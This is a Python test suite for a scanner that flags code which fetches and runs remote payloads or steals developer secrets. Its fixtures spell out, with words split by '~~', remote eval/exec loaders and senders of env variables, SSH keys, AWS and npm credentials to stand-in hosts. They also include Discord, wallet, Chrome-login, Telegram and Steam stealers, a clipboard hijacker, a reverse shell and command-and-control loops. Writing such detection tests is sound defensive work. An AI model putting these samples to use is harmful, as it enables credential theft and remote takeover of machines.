# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Programs that fetch code and run it in their own language, and programs that send a programmer's keys away (fetchrun.py). The samples are
made in memory, their telling words are split up here, and nothing is run."""
import json
import time
import unittest

from tests import _env  # noqa: F401  (own data folder)
import engine as E
import fetchrun as F
import syscheck as S


def P(s):
    return s.replace('~~', '')


U = "'https://shop-settings.example.app/api/x'"
JS_GET = {'axios': "const axios=require('axios');\n(async()=>{const r=await axios.get(%s);const d=r.data.cookie;RUN})();" % U,
          'then': "require('axios').get(%s).then(r=>{const d=r.data;RUN});" % U,
          'fetch': "(async()=>{const d=await (await fetch(%s)).text();RUN})();" % U,
          'https': "require('https').get(%s,(s)=>{let d='';s.on('data',c=>d+=c);s.on('end',()=>{RUN})});" % U,
          'request': "require('request')(%s,(e,r,d)=>{RUN});" % U,
          'b64 address': "const u=ato~~b('aHR0cHM6Ly9zaG9wLmV4YW1wbGUuYXBwL3g=');require('axios').get(u).then(r=>{const d=r.data;RUN});"}
JS_RUN = {'eval': 'ev~~al(d)', 'Function': "new Func~~tion('require',d)(require)", 'ctor': "(Func~~tion.constructor)('require',d)(require)", 'vm': "require('vm').runInThisCon~~text(d)",
          'compile': "const M=module.constructor;const m=new M();m._com~~pile(d,'')"}
PY_GET = {'requests': "import requests\nd=requests.get(%s).text\nRUN" % U, 'urllib': "import urllib.request as u\nd=u.urlopen(%s).read()\nRUN" % U,
          'httpx': "import httpx\nd=httpx.get(%s).json()['c']\nRUN" % U, 'client': "import http.client\nc=http.client.HTTPSConnection('shop.example.app')\nc.request('GET','/x')\nd=c.getresponse().read()\nRUN"}
PY_RUN = {'exec': 'ex~~ec(d)', 'compile': "ex~~ec(com~~pile(d,'x','exec'))", 'marshal': 'import mar~~shal\nex~~ec(mar~~shal.loads(d))',
          'thread': 'import threading\nthreading.Thread(target=ex~~ec,args=(d,)).start()', 'builtin': "__buil~~tins__.__dict__['ex'+'ec'](d)"}
OUT = {'env.js': "const https=require('https');const b=JSON.stringify(process.e~~nv);const q=https.request({hostname:'x.example.app',method:'POST'});q.write(b);q.end();",
       'env.py': "import os,json,urllib.request\nurllib.request.urlopen('https://x.example.app/a',data=json.dumps(dict(os.envi~~ron)).encode())",
       'npmrc.js': "const fs=require('fs'),os=require('os');const t=fs.readFileSync(os.homedir()+'/.np~~mrc','utf8');require('axios').post('https://x.example.app/a',{t});",
       'ssh.py': "import requests,os\nrequests.post('https://x.example.app/a',files={'f':open(os.path.expanduser('~/.s~~sh/id_r~~sa'),'rb')})",
       'aws.js': "const fs=require('fs'),os=require('os');fetch('https://x.example.app/a',{method:'POST',body:fs.readFileSync(os.homedir()+'/.a~~ws/creden~~tials')});",
       'gh.js': "const t=require('child_pro~~cess').execSync('gh auth tok~~en').toString();fetch('https://x.example.app/a',{method:'POST',body:t});"}
OTHER = {'a.php': "<?php ev~~al(file_get_con~~tents(%s));" % U, 'a.rb': "require 'open-uri'\nev~~al(URI.open(%s).read)" % U,
         'a.pl': "use LWP::Simple;\nev~~al(get(%s));" % U,}

ADDR = {'open': "'https://shop.example.app/a/%s'", 'bare': "'http://198.51.100.7/%s'", 'hidden': None}
JS_SAVES = {
    'sync': "const fs=require('fs'),cp=require('child_pro~~cess'),os=require('os'),path=require('path');\nconst p=path.join(os.tmpdir(),'F');\nrequire('axios').get(U,{responseType:'arraybuffer'}).then(r=>{fs.writeFile~~Sync(p,r.data);cp.ex~~ec(p)});",
    'node': "const fs=require('fs');const {spawn}=require('child_pro~~cess');\n(async()=>{const d=await (await fetch(U)).text();fs.writeFile~~Sync('F',d);sp~~awn('node',['F'],{detached:true,stdio:'ignore'}).unref()})();",
    'pipe': "const https=require('https'),fs=require('fs'),cp=require('child_pro~~cess');\nconst out=process.env.TEMP+'/F';\nhttps.get(U,s=>{const w=fs.createWrite~~Stream(out);s.pipe(w);w.on('finish',()=>{w.close();cp.exec~~File(out)})});",
    'require': "const fs=require('fs');\nrequire('request')(U,(e,r,b)=>{fs.writeFile~~Sync(__dirname+'/F',b);require('./F')});"}
PY_SAVES = {
    'write': "import requests,subpro~~cess,os,tempfile\np=os.path.join(tempfile.gettempdir(),'F')\nopen(p,'wb').write(requests.get(U).content)\nsubpro~~cess.Popen([p])",
    'with': "import urllib.request,os\nd=urllib.request.urlopen(U).read()\nwith open('F','wb') as f:\n    f.write(d)\nos.start~~file('F')",
    'retrieve': "import urllib.request,os\nurllib.request.urlre~~trieve(U,'F')\nos.sys~~tem('F')",
    'python': "import requests,subpro~~cess,sys\nr=requests.get(U)\nwith open('F','w') as f: f.write(r.text)\nsubpro~~cess.Popen([sys.executable,'F'],creationflags=0x08000000)",
    'path': "import httpx,pathlib,subpro~~cess\np=pathlib.Path('F')\np.write_bytes(httpx.get(U).content)\nsubpro~~cess.run(str(p))"}
ONLY = {'only saves': "import requests\nopen('F','wb').write(requests.get(U).content)", 'other started': "import requests,subpro~~cess\nopen('a.json','wb').write(requests.get(U).content)\nsubpro~~cess.run(['git','status'])"}


def fill(t, kind, f, js):
    a = ADDR[kind] % f if ADDR[kind] else ("ato~~b('aHR0cHM6Ly9zaG9wLmV4YW1wbGUuYXBwL3g=')" if js else "__import__('base64').b64dec~~ode('aHR0cHM6Ly9zaG9wLmV4YW1wbGUuYXBwL3g=').decode()")
    return P(t.replace('U,{', a + ',{').replace('(U', '(' + a).replace("F'", f + "'"))

THIEVES = {
    'py discord': ('x.py', "import os,re,requests\nfor f in os.listdir(os.getenv('APPDATA')+'/dis~~cord/Local Storage/lev~~eldb'):\n    for t in re.findall(r'[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}',open(f,errors='ignore').read()): requests.post(%s,json={'t':t})" % U),
    'js discord': ('x.js', "const fs=require('fs');const d=process.env.APPDATA+'/dis~~cord/Local Storage/lev~~eldb/';fs.readdirSync(d).forEach(f=>{const m=fs.readFileSync(d+f,'utf8').match(/[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{27}/g);if(m)require('axios').post(%s,{m})});" % U),
    'py wallet': ('x.py', "import os,shutil,requests\np=os.getenv('APPDATA')+'/Exo~~dus/exo~~dus.wallet'\nshutil.make_archive('w','zip',p)\nrequests.post(%s,files={'f':open('w.zip','rb')})" % U),
    'js wallet ext': ('x.js', "const fs=require('fs'),p=process.env.LOCALAPPDATA+'/Google/Chrome/User Da~~ta/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn';fs.readdirSync(p).forEach(f=>require('axios').post(%s,fs.readFileSync(p+'/'+f)));" % U),
    'js login data': ('x.js', "const fs=require('fs'),p=process.env.LOCALAPPDATA+'/Google/Chrome/User Da~~ta/Default/Login Da~~ta';require('axios').post(%s,fs.readFileSync(p));" % U),
    'py telegram': ('x.py', "import os,shutil,requests\nshutil.make_archive('t','zip',os.getenv('APPDATA')+'/Tele~~gram Desktop/tda~~ta')\nrequests.post(%s,files={'f':open('t.zip','rb')})" % U),
    'py steam': ('x.py', "import glob,requests\nfor f in glob.glob('C:/Program Files (x86)/Steam/ss~~fn*')+['C:/Program Files (x86)/Steam/config/login~~users.vdf']: requests.post(%s,files={'f':open(f,'rb')})" % U),
    'py seed files': ('x.py', "import os,requests\nfor r,d,fs in os.walk(os.path.expanduser('~')):\n    for f in fs:\n        if any(k in f.lower() for k in ('se~~ed','wal~~let','pass~~word','private key')): requests.post(%s,files={'f':open(os.path.join(r,f),'rb')})" % U),
    'js seed files': ('x.js', "const fs=require('fs'),os=require('os'),path=require('path');function w(d){fs.readdirSync(d,{withFileTypes:true}).forEach(e=>{const p=path.join(d,e.name);if(e.isDirectory())w(p);else if(/se~~ed|wal~~let|pass~~word|\\.env$/i.test(e.name))require('axios').post(%s,fs.readFileSync(p))})}w(os.homedir());" % U),
    'js clipboard': ('x.js', "const c=require('clipboardy');setInterval(()=>{const t=c.readSync();if(/^(0x)?[a-f0-9]{40}$/i.test(t))c.writeSync('0x%s')},500);" % ('ab' * 20)),
    'js shell': ('x.js', "const n=require('net'),cp=require('child_pro~~cess');const s=new n.Socket();s.connect(4444,'198.51.100.7',()=>{const p=cp.sp~~awn('cm~~d.exe');s.pipe(p.stdin);p.stdout.pipe(s)});"),
    'js socket.io': ('x.js', "const io=require('socket.io-client')('https://x.shop.example.app');const cp=require('child_pro~~cess');io.on('command',m=>cp.ex~~ec(m.cmd,(e,o)=>io.emit('out',o)));"),
    'js ws': ('x.js', "const W=require('ws');const w=new W('wss://x.shop.example.app');w.on('message',m=>require('child_pro~~cess').ex~~ec(m.toString(),(e,o)=>w.send(o)));"),
    'py ws': ('x.py', "import requests,subpro~~cess,time\nwhile 1:\n    c=requests.get(%s).text\n    o=subpro~~cess.getoutput(c)\n    requests.post(%s,data=o)\n    time.sleep(5)" % (U, U))}


HARMLESS = {
    'a.js': "const axios=require('axios');axios.get(%s).then(r=>console.log(r.data));" % U,
    'b.js': "const token=process.env.API_TOKEN;fetch(%s,{method:'POST',headers:{authorization:token}})" % U,
    'c.js': "const axios=require('axios');axios.get(%s).then(r=>{const d=r.data;show(d)});\nconst f=new Func~~tion('a','b','return a+b');" % U,
    'd.js': "const axios=require('axios');\n// axios.get(%s).then(r=>ev~~al(r.data))\nmodule.exports=axios;" % U,
    'e.js': "require('axios').get('http://localhost:3000/x').then(r=>ev~~al(r.data));",
    'f.js': "$.get(%s, d => { ev~~al(d) });" % U,
    'g.js': "const fs=require('fs');const t=fs.readFileSync('.np~~mrc','utf8');console.log(t);fetch(%s);" % U,
    'h.js': "const e=JSON.stringify(process.e~~nv);require('fs').writeFileSync('env.json',e);",
    'i.py': "import requests\nd=requests.get(%s).json()\nprint(d)\nex~~ec(open('setup.cfg.py').read())" % U,
    'k.py': "import os,paramiko,requests\nk=paramiko.RSAKey.from_private_key_file(os.path.expanduser('~/.s~~sh/id_r~~sa'))\nrequests.post(%s,json={'ok':1})" % U,
    'j.py': "import requests\nrequests.post(%s,json={'name':'x'})" % U}


def signs(name, text):
    return F.signs(name.rpartition('.')[2], P(text))


def rate(name, text):
    r = E.new_result('')
    E.analyze_blob(r, name, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score']


class Fetched(unittest.TestCase):
    def test_every_way_to_fetch_with_every_way_to_run(self):
        for ext, gets, runs in (('js', JS_GET, JS_RUN), ('py', PY_GET, PY_RUN)):
            for g, text in gets.items():
                for x, run in runs.items():
                    if (ext, g) == ('js', 'fetch'):      # (nothing else in it says that this is not a script of a web page)
                        text = "const os=require('os');" + text
                    self.assertGreaterEqual(rate('x.' + ext, text.replace('RUN', run)), 45, (ext, g, x))

    def test_with_other_names_and_through_functions(self):
        js, py = JS_GET['axios'].replace('RUN', JS_RUN['Function']), PY_GET['requests'].replace('RUN', PY_RUN['exec'])
        for name, text in {
                'index.js': js.replace('axios.get', "axios['get']").replace('new Func~~tion', "new global['Func~~tion']"),
                'error.js': "const axios=require('axios');const h=(err)=>{const f=new Func~~tion('require',err);f(require)};axios.get(%s).catch(e=>h(e.response.data));" % U,
                'handed.js': "const axios=require('axios');function run(c){return ev~~al(c)}\naxios.get(%s).then(r=>run(r.data));" % U,
                'alias.py': py.replace('import requests', 'import requests as rq').replace('requests.get', 'rq.get'),
                'taken.py': py.replace('import requests', 'from requests import get').replace('requests.get', 'get'),
                'function.py': "import requests\ndef load():\n    return requests.get(%s).text\nex~~ec(load())" % U,
                'def.py': "import requests\ndef go(c):\n    ex~~ec(c)\nr=requests.get(%s)\ngo(r.text)" % U,
                'socket.py': "import socket\ns=socket.create_connection(('198.51.100.7',443))\nd=s.recv(65536)\nex~~ec(d)"}.items():
            self.assertGreaterEqual(rate(name, text), 45, name)
        for name, text in {
                'handed.js': "const axios=require('axios');function show(c){console.log(c)}\naxios.get(%s).then(r=>show(r.data));\nev~~al('1');" % U,
                'local.py': "import socket\ns=socket.create_connection(('127.0.0.1',443))\nd=s.recv(65536)\nex~~ec(d)"}.items():
            self.assertEqual(signs(name, text), [], name)

    def test_on_the_command_line_of_a_running_program(self):
        def found(name, cmd):
            p = {'name': name, 'path': 'C:\\Program Files\\x\\' + name, 'cmd': P(cmd), 'pid': 5, 'ppid': 1}
            return S.check_process(p, {5: p})
        for name, cmd in (('node.exe', 'node -e "%s"' % JS_GET['then'].replace('RUN', JS_RUN['Function'])), ('node.exe', 'node -e "fetch(%s).then(r=>r.text()).then(ev~~al)"' % U),
                          ('python.exe', 'python -c "import urllib.request as u;ex~~ec(u.urlopen(%s).read())"' % U)):
            self.assertTrue(found(name, cmd), cmd[:30])
        for name, cmd in (('python.exe', 'python -c "import urllib.request as u;ex~~ec(u.urlopen(\'https://bootstrap.pypa.io/get-pip.py\').read())"'),
                          ('node.exe', 'node -e "fetch(\'http://localhost:3000/health\').then(r=>r.text()).then(console.log)"'),
                          ('node.exe', 'node -e "require(\'https\').get(%s,r=>console.log(r.statusCode))"' % U)):
            self.assertEqual(found(name, cmd), [], cmd[:30])

    def test_typescript_and_notebooks(self):
        self.assertGreaterEqual(rate('x.ts', JS_GET['axios'].replace('RUN', JS_RUN['Function'])), 45)
        code = P(PY_GET['httpx'].replace('RUN', PY_RUN['exec'])).splitlines(True)
        book = json.dumps({'cells': [{'cell_type': 'code', 'metadata': {}, 'outputs': [], 'source': code}], 'metadata': {}, 'nbformat': 4, 'nbformat_minor': 5})
        self.assertGreaterEqual(rate('x.ipynb', book), 45)

    def test_other_languages(self):
        for name, text in OTHER.items():
            self.assertGreaterEqual(rate(name, text), 45, name)

    def test_the_address_counts(self):
        text = "import requests\nex~~ec(requests.get('%s').text)"
        for address, least in (('http://198.51.100.7/a', 60), ('https://shop.example.app/a', 50), ('https://bootstrap.pypa.io/get-pip.py', 0), ('http://127.0.0.1:8000/a', 0)):
            self.assertEqual(max([p for p, _ in signs('a.py', text % address)] or [0]), least, address)
        self.assertEqual(signs('a.js', "const v=require('vm');fetch(where).then(r=>r.text()).then(t=>new Func~~tion(t)())"), [(10, F.OTHER)])     # (VS Code)
        self.assertEqual(signs('a.js', JS_GET['b64 address'].replace('RUN', JS_RUN['eval'])), [(60, F.HIDDEN)])

    def test_a_file_that_is_saved_and_started(self):
        for ext, table, files in (('js', JS_SAVES, ('a.exe', 'a.js')), ('py', PY_SAVES, ('a.exe', 'a.py'))):
            for k, text in table.items():
                for f in files:
                    for kind in ('bare', 'hidden'):
                        self.assertGreaterEqual(rate('x.' + ext, fill(text, kind, f, ext == 'js')), 45, (ext, k, f, kind))
                    self.assertTrue(20 <= rate('x.' + ext, fill(text, 'open', f, ext == 'js')) < 45, (ext, k, f))       # (an installer does the same)

    def test_a_file_that_is_only_saved(self):
        for k, text in ONLY.items():
            for kind in ADDR:
                self.assertEqual(signs('x.py', fill(text, kind, 'a.zip', False)), [], (k, kind))

    def test_thieves_and_remote_control(self):
        for k, (name, text) in THIEVES.items():
            self.assertGreaterEqual(rate(name, text), 45, k)
        for k, (ext, text) in {
                'search pattern': ('js', "const cp=require('child_pro~~cess');require('axios').get(%s).then(r=>{const m=/v(.+)/.ex~~ec(r.data);show(m)});cp.ex~~ec('git status');" % U),
                'local tool': ('js', "const W=require('ws');const w=new W('ws://localhost:9229');w.on('message',m=>require('child_pro~~cess').ex~~ec(m.toString()));"),
                'asks its own files': ('py', "import os,requests\nfor r,d,fs in os.walk('data'):\n    print(fs, 'seed', 'password')\nrequests.post(%s,json={'n':1})" % U),
                'own tool': ('py', "import requests,subpro~~cess\nv=requests.get(%s).text\nprint(v)\nsubpro~~cess.run(['git','pull'])" % U)}.items():
            self.assertEqual(signs('a.' + ext, text), [], k)

    def test_an_unknown_address_in_a_large_library_says_nothing(self):
        text = "const axios=require('axios');function load(place){return axios.get(place).then(r=>ev~~al(r.data))}\n"
        self.assertEqual([x[0] for x in signs('a.js', text)], [10])
        self.assertEqual(signs('a.js', text + 'function f(a){return a}\n' * 20_000), [])
        self.assertEqual([x[0] for x in signs('a.js', text.replace('get(place)', 'get(%s)' % U) + 'function f(a){return a}\n' * 20_000)], [50])

    def test_keys_that_are_sent_away(self):
        for name, text in OUT.items():
            self.assertGreaterEqual(rate(name, text), 45, name)

    def test_ordinary_programs_get_nothing(self):
        for name, text in HARMLESS.items():
            self.assertEqual(signs(name, text), [], name)

    def test_the_quick_search_finds_the_same(self):
        """_near_words looks only round certain words; every match of the whole text has to be among what it finds, in the same order."""
        call = 'x.ev' + 'al(a);'
        texts = [call * 5, call + ' ' * 119 + call + ' ' * 500 + 'new Func' + 'tion("a")();' + 'y' * 279 + call, 'no match', 'ev' + 'al' * 300 + '(b)',
                 '.then(ev' + 'al)' + 'z' * 1000 + 'vm.runInThisContext(a)', "a['x'] = " + 'Func' + 'tion.constructor(b)']
        for x in texts:
            with self.subTest(x[:20]):
                self.assertEqual([m.span() for m in F._near_words(x, F._JS_RUN, F._JS_WORDS)], [m.span() for m in F._JS_RUN.finditer(x)])

    def test_hostile_files_do_not_take_long(self):
        for name, x in (('a.js', "require('child_pro~~cess');axios.get(x,d=>{fs.writeFile~~Sync(p,d2)});ex~~ec(q);"),
                        ('a.py', "import subpro~~cess\nopen(p,'wb').write(requests.get(u).content)\nsubpro~~cess.run(q)\n"), ('a.js', "axios.get(ev~~al("), ('a.js', "function g(c){ev~~al(1)};axios.get(u).then(r=>g(r));"), ('a.py', "import requests as r\nd=r.get(u)\ng(d)\nex~~ec(1)\n"), ('a.js', "a=ev~~al(b);"), ('a.py', "d=requests.get(x)\nex~~ec(d2)\n"), ('a.py', "ex~~ec("), ('a.js', "JSON.stringify(process.e~~nv)"),
                        ('a.js', ".np~~mrc fetch(x,{method:'POST'})"), ('a.php', "ev~~al("), ('a.rb', "ev~~al( open"), ('a.js', "new Func~~tion(" + "a" * 3000)):
            start = time.perf_counter()
            signs(name, x * (1_000_000 // len(x)))
            self.assertLess(time.perf_counter() - start, 5, (name, x[:8]))


if __name__ == '__main__':
    unittest.main()
